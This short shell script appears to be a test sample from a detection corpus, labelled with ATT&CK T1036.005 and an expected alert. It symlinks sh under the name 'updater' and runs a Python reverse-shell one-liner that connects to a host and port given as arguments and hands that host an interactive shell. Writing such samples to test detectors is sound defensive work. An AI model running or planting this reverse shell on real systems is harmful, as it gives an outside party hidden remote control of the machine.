#!/bin/sh
# @file symlinked-shell.sh
# @brief A symbolic link to sh under a name that says nothing, started on a connection: the path that was executed hides the shell, and the name of the file that runs does not.
# @author Santiago Caicedo
#
# source: masquerading (ATT&CK T1036.005) with a link in place of a copy, written for this corpus
# mode: reverse-tcp
# needs: python3 ln
# expect: alert
# rule: R1
# severity: critical

dir=$(mktemp -d) || exit 1
ln -s "$(command -v sh)" "$dir/updater" || exit 1
exec python3 -c 'import socket,os,sys;s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl(sys.argv[3],"updater","-i")' "$1" "$2" "$dir/updater"
